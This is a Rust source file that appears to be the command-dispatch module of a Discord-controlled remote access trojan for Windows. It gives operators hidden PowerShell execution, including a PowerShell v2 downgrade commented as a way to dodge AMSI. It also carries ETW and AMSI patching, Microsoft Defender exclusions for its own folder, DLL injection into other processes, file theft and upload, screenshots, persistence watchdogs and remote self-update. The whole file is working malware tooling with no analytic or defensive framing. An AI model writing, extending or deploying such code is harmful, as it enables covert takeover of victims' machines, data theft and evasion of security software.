//! The command table: control commands, builtins, update and rollback.
use std::time::Duration;

use crate::cmd;
use crate::net;
use crate::os;

use super::run::{restart, Ctx};
use super::util::{is_elevated, is_hex64, pe_is_dll, sandbox_score, uptime, valid_pe};
use super::VERSION;

/// Cmdlet shape (Verb-Noun, `$env:`, common verbs) selects PowerShell.
fn looks_ps(s: &str) -> bool {
    let first = s.split_whitespace().next().unwrap_or("");
    let verb = first
        .split_once('-')
        .map(|(v, _)| v)
        .filter(|v| {
            v.chars()
                .next()
                .map(|c| c.is_ascii_uppercase())
                .unwrap_or(false)
        })
        .is_some();
    verb || s.contains("$env:") || s.contains("Get-") || s.contains("Select-")
}

fn run_ps(line: &str, v2: bool) -> cmd::Out {
    let mut v = vec![
        "powershell".to_string(),
        "-nop".into(),
        "-w".into(),
        "hidden".into(),
    ];
    if v2 {
        // PSv2 has no AMSI at all
        v.push("-v".into());
        v.push("2".into());
    }
    v.push("-c".into());
    v.push(line.to_string());
    let (code, so, se, to, trunc) = cmd::run_process(&v);
    let mut s = String::from_utf8_lossy(&so).into_owned();
    if !se.is_empty() {
        s.push_str(&String::from_utf8_lossy(&se));
    }
    if trunc {
        s.push_str("\n[output truncated]");
    }
    if to {
        s.push_str("\n[timeout]");
    }
    if s.is_empty() {
        s = format!("[exit {code}]");
    }
    let mut o = cmd::Out::t(s).code();
    o = o.lvl(if code == 0 {
        cmd::Level::Success
    } else {
        cmd::Level::Error
    });
    o
}

pub fn handle(ctx: &Ctx, cmd: &str, files: &[String], msg_id: &str) -> cmd::Out {
    let mut out = cmd::Out::default();
    let rest = cmd.trim_start_matches('!');
    let (name, arg) = match rest.split_once(' ') {
        Some((n, a)) => (n, a.trim()),
        None => (rest, ""),
    };
    // recorded in the footer so the operator sees which tier actually ran
    let tier: &'static str = match name {
        "run" | "r" => {
            if arg.trim() == "ls" || arg.trim() == "id" {
                "run:builtin"
            } else if looks_ps(arg) {
                "run:psh"
            } else {
                "run:shell"
            }
        }
        "shell" => "shell",
        "cmd" => "cmd",
        "psh" => "psh",
        "psh2" => "psh2",
        "exec" => "exec",
        _ => "builtin",
    };
    match name {
        "status" => {
            let s = ctx.st.lock().unwrap();
            let auth = s.get("auth").unwrap_or_else(|| {
                let a = ctx.client.auth_status();
                if a == 0 {
                    "0".into()
                } else {
                    a.to_string()
                }
            });
            let persist = s.get("persist").unwrap_or_else(|| "?".into());
            let chan = s.get("chan").unwrap_or_default();
            let how = s.get("chan_how").unwrap_or_default();
            let allow = s.get("allow").unwrap_or_else(|| "all".into());
            let mode = if os::persist::is_dll() { "dll" } else { "exe" };
            let (etw, amsi) = os::evasion::report();
            let mut rows = vec![
                ("PID".to_string(), std::process::id().to_string()),
                ("UPTIME".into(), format!("{}s", uptime())),
                ("VERSION".into(), VERSION.into()),
                ("AUTH".into(), auth.clone()),
                ("PERSIST".into(), persist.clone()),
                ("MODE".into(), mode.into()),
                ("ELEV".into(), u8::from(is_elevated()).to_string()),
                ("SANDBOX".into(), sandbox_score().to_string()),
                (
                    "SYSCALLS".into(),
                    u8::from(os::syscalls::direct()).to_string(),
                ),
                ("ETW".into(), u8::from(etw).to_string()),
                ("AMSI".into(), u8::from(amsi).to_string()),
                ("ALLOW".into(), allow),
                ("CHAN".into(), format!("{chan} ({how})")),
            ];
            if let Some(c) = s.get("crash") {
                rows.push(("CRASH".into(), c));
            }
            if s.get("guild_err").is_some() {
                rows.push(("GUILD".into(), "invalid".into()));
            }
            if s.get("token_err").is_some() {
                rows.push(("TOKEN".into(), "placeholder".into()));
            }
            if let Some(d) = s.get("died") {
                rows.push(("DIED".into(), d));
            }
            if let Some(x) = s.get("last_exit") {
                rows.push(("LAST EXIT".into(), x));
            }
            // two pairs per row; a long value takes the row alone and the
            // next row stays available for pairing
            let mut lines = Vec::new();
            let mut i = 0;
            while i < rows.len() {
                let (k, v) = &rows[i];
                if v.len() > 14 {
                    lines.push(format!("{k:<10}{v}"));
                    i += 1;
                } else if i + 1 < rows.len() && rows[i + 1].1.len() <= 14 {
                    lines.push(format!(
                        "{:<10}{:<14}| {:<10}{}",
                        k,
                        v,
                        rows[i + 1].0,
                        rows[i + 1].1
                    ));
                    i += 2;
                } else {
                    lines.push(format!("{k:<10}{v}"));
                    i += 1;
                }
            }
            out.text = lines.join("\n");
            out.code = true;
            out.level = if s.get("token_err").is_some() || s.get("guild_err").is_some() {
                cmd::Level::Error
            } else if auth != "0" || persist != "ok" {
                cmd::Level::Warning
            } else {
                cmd::Level::Success
            };
        }
        "ls" | "id" => {
            let s = ctx.st.lock().unwrap();
            let rows = [
                ("NODE", s.get("node").unwrap_or_default()),
                (
                    "USER",
                    if is_elevated() {
                        "elev".into()
                    } else {
                        "user".into()
                    },
                ),
                (
                    "MODE",
                    if os::persist::is_dll() {
                        "dll".into()
                    } else {
                        "exe".into()
                    },
                ),
            ];
            out.text = rows
                .iter()
                .map(|(k, v)| format!("{k:<6}{v}"))
                .collect::<Vec<_>>()
                .join("\n");
            out.code = true;
        }
        "help" => {
            let rows = [
                ("-- select", ""),
                ("!ls", "this host"),
                ("!all <cmd>", "every host"),
                ("!sel <node|host> <cmd>", "matching hosts"),
                ("!host <substr> <cmd>", "name contains"),
                ("a bare line works:", "!sel 12ab Get-ChildItem"),
                ("", ""),
                ("-- run", ""),
                ("<line>", "auto: builtin, shell, or PowerShell"),
                ("  order", "builtin > PowerShell shape > shell"),
                ("  footer", "-# via ... shows the tier used"),
                ("!cmd / !psh / !shell", "force that tier"),
                ("!shell <line>", "own shell: | ; && > %VAR%"),
                ("!cmd <line>", "cmd /c line"),
                ("!psh <line>", "PowerShell hidden"),
                ("!psh2 <line>", "PowerShell v2"),
                ("!exec <prog> [args]", "direct spawn"),
                ("", ""),
                ("-- files", ""),
                ("!get <path>", "download"),
                ("!put <path> + attachment", "upload"),
                ("!screenshot", "screen capture"),
                ("", ""),
                ("-- agent", ""),
                ("!status", "health, last exit"),
                ("!ip", "public IP"),
                ("!sleep <s>", "park the link"),
                ("!kill", "kill the running command"),
                ("!exit", "stop this agent"),
                ("", ""),
                ("-- more", ""),
                ("!allow <id|all|clear>", "allowlist"),
                ("!deny <id>", "drop from allowlist"),
                ("!token [<t>|clear]", "bot token"),
                ("!guild <id>", "switch guild"),
                ("!chan <id>", "pin channel"),
                ("!update <src> <hmac>", "signed update"),
                ("!rollback", "restore previous"),
                ("!watchdog [on|system|off]", "recovery task"),
                ("!evasion", "patch state"),
                ("!clean", "scrub files"),
                ("!defender [status|list|exclude|remove]", "Defender"),
                ("!inject <pid> <dll>", "load a DLL"),
                ("!mods <pid>", "modules"),
                ("!uninstall", "remove all"),
            ];
            out.text = rows
                .iter()
                .map(|(k, v)| {
                    if k.starts_with("--") {
                        k.to_string()
                    } else if v.is_empty() {
                        String::new()
                    } else {
                        format!("{k:<40}{v}")
                    }
                })
                .collect::<Vec<_>>()
                .join("\n");
            out.code = true;
        }
        "shell" => out = cmd::run_shell(arg),
        "cmd" => out = cmd::run_cmd(arg),
        "exec" => out = cmd::run(arg.trim_start_matches('!')),
        // one entry point: builtin, else shell, else PowerShell for cmdlets.
        // A selector tail without "!" lands here, so "!sel 12ab Get-ChildItem"
        // works without knowing the tiers.
        "run" | "r" => {
            if arg.trim().is_empty() {
                out.text = "usage: <line> — e.g. !sel 12ab Get-ChildItem".into();
            } else if arg.trim() == "ls" || arg.trim() == "id" {
                // "ls" keeps its bot meaning (host row); dir lists files
                out = handle(ctx, "!ls", files, msg_id);
            } else if looks_ps(arg) {
                out = run_ps(arg, false);
            } else {
                out = cmd::run_shell(arg);
            }
        }
        "psh" | "psh2" => out = run_ps(arg, name == "psh2"),
        "evasion" => {
            let st = os::evasion::apply_all();
            out.text = format!(
                "etw:{} amsi:{} direct-syscalls:{}",
                u8::from(st.etw),
                u8::from(st.amsi),
                u8::from(os::syscalls::direct())
            );
        }
        "clean" => {
            let dir = os::state::state_dir();
            let mut removed = Vec::new();
            for f in ["update.exe", "crash.txt", "selftest.txt"] {
                if std::fs::remove_file(dir.join(f)).is_ok() {
                    removed.push(f);
                }
            }
            for ext in ["old", "bad", "bak"] {
                if std::fs::remove_file(os::persist::target().with_extension(ext)).is_ok() {
                    removed.push("image leftovers");
                    break;
                }
            }
            ctx.st.lock().unwrap().del("crash");
            ctx.st.lock().unwrap().flush();
            out.text = if removed.is_empty() {
                "state cleaned".into()
            } else {
                format!("removed: {}", removed.join(", "))
            };
        }
        "get" => {
            let path = arg.trim();
            if path.is_empty() {
                out.text = "usage: !get <path>".into();
            } else {
                match std::fs::read(path) {
                    Ok(b) if b.len() <= 8 * 1024 * 1024 => {
                        let name = std::path::Path::new(path)
                            .file_name()
                            .map(|n| n.to_string_lossy().into_owned())
                            .unwrap_or_else(|| "file.bin".into());
                        out.files.push((name, b));
                        out.level = cmd::Level::Success;
                    }
                    Ok(b) => {
                        out.level = cmd::Level::Warning;
                        out.text = format!("too large ({} B, cap 8 MiB)", b.len());
                    }
                    Err(e) => {
                        out.level = cmd::Level::Error;
                        out.text = format!("{e}");
                    }
                }
            }
        }
        "put" => {
            let path = arg.trim();
            let url = files.first();
            match (path.is_empty(), url) {
                (true, _) | (false, None) => {
                    out.text = "usage: !put <path> (with a file attached)".into()
                }
                (false, Some(u)) => match ctx.client.download(u, 8 * 1024 * 1024) {
                    Some(b) => {
                        out.text = match std::fs::write(path, &b) {
                            Ok(_) => format!("wrote {} B to {path}", b.len()),
                            Err(e) => format!("{e}"),
                        }
                    }
                    None => out.text = "download failed".into(),
                },
            }
        }
        "inject" => {
            let (pid, dll) = match arg.split_once(' ') {
                Some((p, d)) => (p.trim().parse::<u32>().ok(), Some(d.trim())),
                None => (arg.trim().parse::<u32>().ok(), None),
            };
            out.text = match (pid, dll) {
                (Some(p), Some(d)) => match os::inject::inject(p, std::path::Path::new(d)) {
                    Ok(base) => {
                        out.level = cmd::Level::Success;
                        format!("loaded at {base:#x}")
                    }
                    Err(e) => {
                        out.level = cmd::Level::Error;
                        format!("inject: {e}")
                    }
                },
                _ => "usage: !inject <pid> <dll path>".into(),
            };
        }
        "mods" => {
            out.text = match arg.trim().parse::<u32>() {
                Ok(p) => {
                    out.level = cmd::Level::Info;
                    os::inject::modules(p)
                }
                Err(_) => "usage: !mods <pid>".into(),
            };
        }
        "watchdog" => match arg {
            "" => {
                out.text = if os::persist::watchdog_on() {
                    "watchdog on".into()
                } else {
                    "watchdog off".into()
                }
            }
            "system" if !is_elevated() => {
                out.level = cmd::Level::Warning;
                out.text = "watchdog system needs an elevated agent".into()
            }
            "system" => {
                let ok = os::persist::watchdog("system", true);
                out.level = if ok {
                    cmd::Level::Success
                } else {
                    cmd::Level::Error
                };
                out.text = format!("watchdog system {}", if ok { "ok" } else { "failed" });
            }
            "on" | "off" => {
                let ok = os::persist::watchdog("logon", arg == "on");
                out.level = if ok {
                    cmd::Level::Success
                } else {
                    cmd::Level::Error
                };
                out.text = format!("watchdog {arg} {}", if ok { "ok" } else { "failed" });
            }
            _ => out.text = "usage: !watchdog [on|system|off]".into(),
        },
        "defender" => {
            let root = os::state::state_dir().display().to_string();
            let script = match arg {
                "" | "status" => "Get-MpComputerStatus | Select-Object AMServiceEnabled,RealTimeProtectionEnabled,AntivirusSignatureAge | Format-List".to_string(),
                "list" => "(Get-MpPreference).ExclusionPath".to_string(),
                "exclude" => format!("Add-MpPreference -ExclusionPath '{root}'; 'excluded {root}'"),
                "remove" => format!("Remove-MpPreference -ExclusionPath '{root}'; 'removed {root}'"),
                _ => "Get-MpComputerStatus | Select-Object AMServiceEnabled,RealTimeProtectionEnabled | Format-List".to_string(),
            };
            let v = vec![
                "powershell".to_string(),
                "-nop".into(),
                "-w".into(),
                "hidden".into(),
                "-c".into(),
                script,
            ];
            let (code, so, se, _, _) = cmd::run_process(&v);
            let mut t = String::from_utf8_lossy(&so).into_owned();
            t.push_str(&String::from_utf8_lossy(&se));
            if t.trim().is_empty() {
                t = format!("[exit {code}] (elev:{})", u8::from(is_elevated()));
            }
            out.text = t;
        }
        "ip" => {
            out.text = match net::http::get_public_ip() {
                Some(ip) => ip,
                None => "lookup failed".into(),
            };
        }
        "token" => {
            if arg == "clear" {
                ctx.st.lock().unwrap().del("token");
                ctx.st.lock().unwrap().flush();
                out.text = "token override cleared, restarting".into();
                let c = ctx.chan.lock().unwrap().clone();
                let _ = ctx.client.send_text(&c, &out.text);
                restart(&["--wait", "--now"]);
            } else if arg.is_empty() {
                let has = ctx.st.lock().unwrap().get("token").is_some();
                out.text = if has {
                    "override set".into()
                } else {
                    "using baked token".into()
                };
            } else {
                ctx.st.lock().unwrap().set("token", arg);
                ctx.st.lock().unwrap().flush();
                let c = ctx.chan.lock().unwrap().clone();
                let _ = ctx.client.send_text(&c, "token stored, restarting");
                // keep the secret out of scrollback
                let _ = ctx.client.delete_message(&c, msg_id);
                restart(&["--wait", "--now"]);
            }
        }
        "guild" => {
            if arg.is_empty() {
                out.text = "usage: !guild <id>".into();
            } else {
                let mut s = ctx.st.lock().unwrap();
                s.set("guild", arg);
                s.del("chan");
                s.del("name");
                s.flush();
                drop(s);
                let c = ctx.chan.lock().unwrap().clone();
                let _ = ctx.client.send_text(&c, "guild stored, restarting");
                restart(&["--wait", "--now"]);
            }
        }
        "chan" => {
            if arg.is_empty() {
                out.text = "usage: !chan <channel id>".into();
            } else {
                let mut s = ctx.st.lock().unwrap();
                s.set("chan", arg);
                s.set("chan_how", "manual");
                s.flush();
                drop(s);
                let c = ctx.chan.lock().unwrap().clone();
                let _ = ctx.client.send_text(&c, "channel pinned, restarting");
                restart(&["--wait", "--now"]);
            }
        }
        "allow" => {
            let mut s = ctx.st.lock().unwrap();
            let cur = s.get("allow").unwrap_or_default();
            if arg.is_empty() || arg == "list" {
                out.text = if cur.is_empty() {
                    "all users".into()
                } else {
                    cur
                };
            } else if arg == "clear" {
                s.del("allow");
                out.text = "allowlist cleared".into();
            } else {
                let mut v: Vec<String> = cur
                    .split(',')
                    .filter(|x| !x.trim().is_empty())
                    .map(|x| x.trim().to_string())
                    .collect();
                for id in arg.split_whitespace() {
                    if !v.iter().any(|x| x == id) {
                        v.push(id.to_string());
                    }
                }
                s.set("allow", &v.join(","));
                out.text = format!("allow: {}", v.join(","));
            }
        }
        "deny" => {
            let mut s = ctx.st.lock().unwrap();
            let cur = s.get("allow").unwrap_or_default();
            if cur.is_empty() {
                out.text = "no allowlist (everyone allowed)".into();
            } else {
                let v: Vec<String> = cur
                    .split(',')
                    .filter(|x| !x.trim().is_empty() && x.trim() != arg)
                    .map(|x| x.trim().to_string())
                    .collect();
                if v.is_empty() {
                    s.del("allow");
                    out.text = "allowlist empty (everyone allowed)".into();
                } else {
                    s.set("allow", &v.join(","));
                    out.text = format!("allow: {}", v.join(","));
                }
            }
        }
        "rollback" => {
            let t = os::persist::target();
            let old = t.with_extension("old");
            if !old.exists() {
                out.level = cmd::Level::Warning;
                out.text = "no rollback image".into();
            } else {
                let bak = t.with_extension("bak");
                let _ = std::fs::remove_file(&bak);
                let _ = std::fs::rename(&t, &bak);
                if std::fs::rename(&old, &t).is_ok() {
                    let mut s = ctx.st.lock().unwrap();
                    s.del("pending");
                    s.flush();
                    drop(s);
                    let c = ctx.chan.lock().unwrap().clone();
                    let _ = ctx.client.send_text(&c, "rolled back, restarting");
                    out.level = cmd::Level::Warning;
                    restart(&["--wait", "--now"]);
                }
                out.level = cmd::Level::Error;
                out.text = "rollback failed".into();
            }
        }
        "update" => {
            let mut parts = arg.split_whitespace();
            let url = parts.next().unwrap_or("");
            let want = parts.next().unwrap_or("");
            let url = files.first().map(|s| s.as_str()).unwrap_or(url);
            if !url.starts_with("https://") {
                out.level = cmd::Level::Error;
                out.text = "update: https URL required".into();
            } else if !is_hex64(want) {
                out.level = cmd::Level::Error;
                out.text = "update: usage: !update <https url|attachment> <hmac>".into();
            } else {
                match ctx.client.download(url, 40 * 1024 * 1024) {
                    Some(b) if b.len() > 64 * 1024 => {
                        if !valid_pe(&b) {
                            out.level = cmd::Level::Error;
                            out.text = "update: not a PE32+ x64 image".into();
                        } else if pe_is_dll(&b) != os::persist::is_dll() {
                            out.text = format!(
                                "update: kind mismatch (running {}, payload {})",
                                if os::persist::is_dll() { "dll" } else { "exe" },
                                if pe_is_dll(&b) { "dll" } else { "exe" }
                            );
                        } else if !cmd::verify_hmac(&b, want) {
                            out.level = cmd::Level::Error;
                            out.text = "update: HMAC mismatch".into();
                        } else {
                            out = do_update(ctx, b);
                            out.level = cmd::Level::Processing;
                        }
                    }
                    Some(b) => {
                        out.level = cmd::Level::Error;
                        out.text = format!("update: too small ({} B)", b.len());
                    }
                    None => {
                        out.level = cmd::Level::Error;
                        out.text = "update: download failed".into();
                    }
                }
            }
        }
        "uninstall" => {
            let c = ctx.chan.lock().unwrap().clone();
            let _ = ctx.client.send_text(&c, "uninstalled");
            os::persist::uninstall();
            std::process::exit(0);
        }
        "exit" => {
            let c = ctx.chan.lock().unwrap().clone();
            let _ = ctx.client.send_text(&c, "bye");
            {
                let mut s = ctx.st.lock().unwrap();
                s.set("exited", "1");
                s.flush();
            }
            std::process::exit(0);
        }
        "screenshot" => out = cmd::screenshot_file(),
        _ => out = cmd::run(rest),
    }
    if out.via.is_empty() {
        out.via = tier;
    }
    if out.text.starts_with("usage:") && out.level == cmd::Level::Info {
        out.level = cmd::Level::Error;
    }
    out
}

fn do_update(ctx: &Ctx, b: Vec<u8>) -> cmd::Out {
    let mut out = cmd::Out::default();
    let target = os::persist::target();
    let tmp = os::state::state_dir().join("update.exe");
    let _ = std::fs::create_dir_all(os::state::state_dir());
    if let Err(e) = std::fs::write(&tmp, &b) {
        out.text = format!("update: write failed: {e}");
        return out;
    }
    let old = target.with_extension("old");
    let _ = std::fs::remove_file(&old);
    if std::fs::rename(&target, &old).is_err() && target.exists() {
        out.text = "update: cannot move target".into();
        return out;
    }
    if let Err(e) = std::fs::copy(&tmp, &target) {
        let _ = std::fs::rename(&old, &target);
        out.text = format!("update: copy failed: {e}");
        return out;
    }
    {
        let mut s = ctx.st.lock().unwrap();
        s.set("pending", "1");
        s.del("pending_try");
        s.flush();
    }
    out.text = format!("updated ({} bytes)", b.len());
    let c = ctx.chan.lock().unwrap().clone();
    let _ = ctx.client.send_text(&c, &out.text);
    let _ = std::process::Command::new(&target)
        .arg("--wait")
        .arg("--now")
        .spawn();
    std::thread::sleep(Duration::from_millis(500));
    std::process::exit(0);
}
